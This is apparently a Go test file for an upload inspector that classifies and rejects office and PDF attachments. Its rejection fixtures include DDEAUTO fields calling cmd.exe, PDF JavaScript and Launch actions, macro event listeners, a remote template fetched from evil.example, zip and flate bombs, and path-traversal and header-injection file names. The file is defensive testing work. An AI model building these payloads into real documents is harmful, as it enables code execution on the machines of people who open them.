package attach

import (
	"archive/zip"
	"bytes"
	"compress/zlib"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

type part struct {
	name, body string
	store      bool
}

func zipOf(t *testing.T, parts ...part) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	for _, p := range parts {
		m := zip.Deflate
		if p.store {
			m = zip.Store
		}
		w, err := zw.CreateHeader(&zip.FileHeader{Name: p.name, Method: m})
		if err != nil {
			t.Fatal(err)
		}
		if _, err := w.Write([]byte(p.body)); err != nil {
			t.Fatal(err)
		}
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

const (
	docxMain = "application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"
	xlsxMain = "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"
	pptxMain = "application/vnd.openxmlformats-officedocument.presentationml.presentation.main+xml"
)

func contentTypes(main string) part {
	return part{name: "[Content_Types].xml", body: `<?xml version="1.0"?><Types>` +
		`<Override PartName="/main.xml" ContentType="` + main + `"/></Types>`}
}

func docx(t *testing.T, extra ...part) []byte {
	return zipOf(t, append([]part{
		contentTypes(docxMain),
		{name: "_rels/.rels", body: `<Relationships><Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>`},
		{name: "word/document.xml", body: `<w:document><w:body><w:p><w:r><w:t>Hello</w:t></w:r></w:p></w:body></w:document>`},
		{name: "word/_rels/document.xml.rels", body: `<Relationships><Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://dragonprincess.info" TargetMode="External"/></Relationships>`},
	}, extra...)...)
}

func odf(t *testing.T, mime string, extra ...part) []byte {
	return zipOf(t, append([]part{
		{name: "mimetype", body: mime, store: true},
		{name: "META-INF/manifest.xml", body: `<manifest:manifest/>`},
		{name: "content.xml", body: `<office:document-content><office:scripts/><office:body/></office:document-content>`},
	}, extra...)...)
}

func pdf(objects ...string) []byte {
	return []byte("%PDF-1.7\n" + strings.Join(objects, "\n") + "\ntrailer\n<< /Root 1 0 R >>\n%%EOF\n")
}

func flate(s string) string {
	var b bytes.Buffer
	zw := zlib.NewWriter(&b)
	_, _ = zw.Write([]byte(s))
	_ = zw.Close()
	return b.String()
}

func TestAccepts(t *testing.T) {
	cases := map[string]struct {
		data []byte
		want Kind
	}{
		"docx": {docx(t), DOCX},
		"xlsx": {zipOf(t, contentTypes(xlsxMain), part{name: "xl/workbook.xml", body: "<workbook/>"},
			part{name: "xl/printerSettings/printerSettings1.bin", body: "benign"}), XLSX},
		"pptx": {zipOf(t, contentTypes(pptxMain), part{name: "ppt/presentation.xml", body: "<p/>"},
			part{name: "ppt/embeddings/Microsoft_Excel_Worksheet.xlsx", body: "chart data"}), PPTX},
		"odt":              {odf(t, ODT.ContentType), ODT},
		"odt about macros": {odf(t, ODT.ContentType, part{name: "styles.xml", body: `<text:p>Excel macro: avoid them.</text:p>`}), ODT},
		"ods":              {odf(t, ODS.ContentType), ODS},
		"odp":              {odf(t, ODP.ContentType), ODP},
		"pdf": {pdf("1 0 obj << /Type /Catalog /OpenAction [3 0 R /Fit] >> endobj",
			"2 0 obj << /S /URI /URI (https://dragonprincess.info) >> endobj",
			"3 0 obj << /Length 9 /Filter /FlateDecode >>\nstream\n"+flate("BT (hi) Tj ET")+"\nendstream\nendobj"), PDF},
	}
	for name, c := range cases {
		t.Run(name, func(t *testing.T) {
			got, err := Inspect(c.data)
			if err != nil {
				t.Fatalf("rejected: %v", err)
			}
			if got != c.want {
				t.Fatalf("kind = %v, want %v", got, c.want)
			}
		})
	}
}

func TestRejects(t *testing.T) {
	big := strings.Repeat("A", 300<<10) // 300 KiB of zeros-ish compresses tiny
	cases := map[string]struct {
		data []byte
		why  string // part of the reason the uploader sees
	}{
		// A1/A2: wrong type, or a polyglot that only parses from the end.
		"html":         {[]byte("<!doctype html><script>alert(1)</script>"), "only PDF"},
		"svg":          {[]byte(`<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>`), "only PDF"},
		"html+zip":     {append([]byte("<html><script>alert(1)</script>"), docx(t)...), "only PDF"},
		"html+pdf":     {append([]byte("<html>"), pdf("1 0 obj << >> endobj")...), "only PDF"},
		"plain zip":    {zipOf(t, part{name: "a.txt", body: "x"}), "only PDF"},
		"truncated":    {[]byte("PK\x03\x04garbage"), "not a readable"},
		"pdf no eof":   {[]byte("%PDF-1.7\n1 0 obj << >> endobj\n"), "incomplete"},
		"docx tmpl":    {zipOf(t, contentTypes("application/vnd.openxmlformats-officedocument.wordprocessingml.template.main+xml")), "not templates"},
		"ppsx":         {zipOf(t, contentTypes("application/vnd.openxmlformats-officedocument.presentationml.slideshow.main+xml")), "slide shows"},
		"odf compress": {zipOf(t, part{name: "mimetype", body: ODT.ContentType}, part{name: "content.xml", body: "<x/>"}), "compressed"},
		"odf other":    {odf(t, "application/vnd.oasis.opendocument.graphics"), "only OpenDocument"},
		// A3: macros.
		"docm":           {zipOf(t, contentTypes("application/vnd.ms-word.document.macroEnabled.main+xml")), "macro-enabled"},
		"vbaProject":     {docx(t, part{name: "word/vbaProject.bin", body: "VBA"}), "macros"},
		"xlsm in xlsx":   {zipOf(t, contentTypes(xlsxMain), part{name: "xl/vbaProject.bin", body: "VBA"}), "macros"},
		"odf basic":      {odf(t, ODS.ContentType, part{name: "Basic/Standard/Module1.xml", body: "Sub Main"}), "macros"},
		"odf scripts":    {odf(t, ODT.ContentType, part{name: "Scripts/python/run.py", body: "import os"}), "macros"},
		"odf listener":   {odf(t, ODT.ContentType, part{name: "styles.xml", body: `<office:event-listeners><script:event-listener script:event-name="dom:load" xlink:href="vnd.sun.star.script:Standard.Module1.Main?language=Basic"/></office:event-listeners>`}), "macros on events"},
		"odf macro url":  {odf(t, ODT.ContentType, part{name: "styles.xml", body: `<text:a xlink:href="macro:///Standard.Module1.Main">x</text:a>`}), "macros on events"},
		"odf sub-doc":    {odf(t, ODT.ContentType, part{name: "Object 1/content.xml", body: `<script:event-listener/>`}), "macros on events"},
		"odf no content": {zipOf(t, part{name: "mimetype", body: ODT.ContentType, store: true}, part{name: "META-INF/manifest.xml", body: "<m/>"}), "no content"},
		// A4: ActiveX and OLE packages.
		"activex": {docx(t, part{name: "word/activeX/activeX1.xml", body: "<ax/>"}), "ActiveX"},
		"ole":     {docx(t, part{name: "word/embeddings/oleObject1.bin", body: "MZ"}), "OLE"},
		// A5: anything loaded from outside the file on open.
		"remote template": {docx(t, part{name: "word/_rels/settings.xml.rels", body: `<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example/t.dotm" TargetMode="External"/></Relationships>`}), "attachedTemplate"},
		"remote image":    {docx(t, part{name: "word/_rels/footer1.xml.rels", body: `<Relationships><Relationship Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" TargetMode="External" Target="https://track.example/p.png" Id="r2"/></Relationships>`}), "image"},
		"external link":   {zipOf(t, contentTypes(xlsxMain), part{name: "xl/externalLinks/externalLink1.xml", body: "<x/>"}), "other workbooks"},
		// A6: DDE, simple and complex fields, any case.
		"dde simple":  {docx(t, part{name: "word/footer1.xml", body: `<w:fldSimple w:instr=" DDEAUTO c:\\windows\\system32\\cmd.exe &quot;/k calc&quot;"/>`}), "DDE"},
		"dde complex": {docx(t, part{name: "word/header1.xml", body: `<w:r><w:instrText xml:space="preserve"> dde "cmd" "/c calc"</w:instrText></w:r>`}), "DDE"},
		// A7/A8: PDF active content, plain, hex-escaped and compressed.
		"pdf js":         {pdf("1 0 obj << /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >> endobj"), "JavaScript"},
		"pdf js escaped": {pdf("1 0 obj << /OpenAction << /S /J#61vaScript /J#53 (x) >> >> endobj"), "JavaScript"},
		"pdf js in objstm": {pdf("4 0 obj << /Type /ObjStm /Filter /FlateDecode >>\nstream\n" +
			flate("<< /S /JavaScript /JS (app.alert(1)) >>") + "\nendstream\nendobj"), "JavaScript"},
		"pdf launch":    {pdf("1 0 obj << /OpenAction << /S /Launch /F (calc.exe) >> >> endobj"), "starts a program"},
		"pdf embedded":  {pdf("1 0 obj << /Names << /EmbeddedFiles 2 0 R >> >> endobj"), "embedded file"},
		"pdf xfa":       {pdf("1 0 obj << /AcroForm << /XFA 5 0 R >> >> endobj"), "XFA"},
		"pdf gotor":     {pdf("1 0 obj << /A << /S /GoToR /F (other.pdf) >> >> endobj"), "another file"},
		"pdf encrypted": {pdf("1 0 obj << >> endobj", "trailer << /Encrypt 9 0 R >>"), "encryption"},
		// A9: bombs.
		"zip declared": {zipOf(t, contentTypes(docxMain), part{name: "word/document.xml", body: big}), ""},
		// A11: the same part twice.
		"duplicate": {docx(t, part{name: "WORD/DOCUMENT.XML", body: "<other/>"}), "twice"},
	}
	for name, c := range cases {
		t.Run(name, func(t *testing.T) {
			_, err := Inspect(c.data)
			if name == "zip declared" {
				// A 300 KiB part is fine; the declared-size cap is checked below.
				if err != nil {
					t.Fatalf("a modest part was rejected: %v", err)
				}
				return
			}
			var r *Rejection
			if !errors.As(err, &r) {
				t.Fatalf("accepted, or failed without a reason: %v", err)
			}
			if !strings.Contains(r.Reason, c.why) {
				t.Fatalf("reason %q does not mention %q", r.Reason, c.why)
			}
		})
	}
}

func TestZipBombIsBounded(t *testing.T) {
	// A part that claims 300 MiB uncompressed: the declared size gives it
	// away before anything is inflated.
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	w, _ := zw.CreateHeader(&zip.FileHeader{Name: "[Content_Types].xml", Method: zip.Deflate})
	_, _ = w.Write([]byte(`<Override ContentType="` + docxMain + `"/>`))
	raw, _ := zw.CreateRaw(&zip.FileHeader{
		Name: "word/document.xml", Method: zip.Store,
		CompressedSize64: 1, UncompressedSize64: 300 << 20,
	})
	_, _ = raw.Write([]byte("x"))
	_ = zw.Close()
	_, err := Inspect(buf.Bytes())
	if err == nil || !strings.Contains(err.Error(), "256 MiB") {
		t.Fatalf("zip bomb: err = %v", err)
	}
}

func TestFlateBombIsBounded(t *testing.T) {
	defer func(old int) { maxInflate = old }(maxInflate)
	maxInflate = 1 << 20
	var b bytes.Buffer
	zw := zlib.NewWriter(&b)
	_, _ = zw.Write(make([]byte, 4<<20))
	_ = zw.Close()
	_, err := Inspect(pdf("1 0 obj << /Filter /FlateDecode >>\nstream\n" + b.String() + "\nendstream\nendobj"))
	if err == nil || !strings.Contains(err.Error(), "too far") {
		t.Fatalf("flate bomb: err = %v", err)
	}
}

func TestCleanName(t *testing.T) {
	cases := []struct {
		in   string
		k    Kind
		want string
	}{
		{"Omada Job Record.xlsx", XLSX, "Omada Job Record.xlsx"},
		{"report.exe", PDF, "report.pdf"},                          // extension comes from the content
		{`..\..\windows\system32\evil.docx`, DOCX, "evil.docx"},    // no paths
		{"../../etc/passwd", ODT, "passwd.odt"},                    //
		{"a\"b\r\nX-Injected: 1.pdf", PDF, "a b X-Injected 1.pdf"}, // no header injection
		{"invoice\u202Efdp.exe", PDF, "invoice fdp.pdf"},           // no bidi spoofing
		{"Café Ünïcode.odt", ODT, "Café Ünïcode.odt"},              // readable names survive
		{"", PPTX, "attachment.pptx"},                              //
		{"...", PPTX, "attachment.pptx"},                           //
		{strings.Repeat("x", 300) + ".pdf", PDF, strings.Repeat("x", 100) + ".pdf"},
	}
	for _, c := range cases {
		if got := CleanName(c.in, c.k); got != c.want {
			t.Errorf("CleanName(%q) = %q, want %q", c.in, got, c.want)
		}
	}
}

// TestSamples checks real documents, when ATTACH_SAMPLES names a directory of
// them. Each file named bad-* must be rejected, every other one accepted.
func TestSamples(t *testing.T) {
	dir := os.Getenv("ATTACH_SAMPLES")
	if dir == "" {
		t.Skip("set ATTACH_SAMPLES to a directory of real documents")
	}
	entries, err := os.ReadDir(dir)
	if err != nil {
		t.Fatal(err)
	}
	for _, e := range entries {
		data, err := os.ReadFile(filepath.Join(dir, e.Name()))
		if err != nil {
			t.Fatal(err)
		}
		k, err := Inspect(data)
		bad := strings.HasPrefix(e.Name(), "bad-")
		switch {
		case bad && err == nil:
			t.Errorf("%s: accepted as %s", e.Name(), k.Label)
		case !bad && err != nil:
			t.Errorf("%s: rejected: %v", e.Name(), err)
		default:
			t.Logf("%s: %s %v", e.Name(), k.Label, err)
		}
	}
}
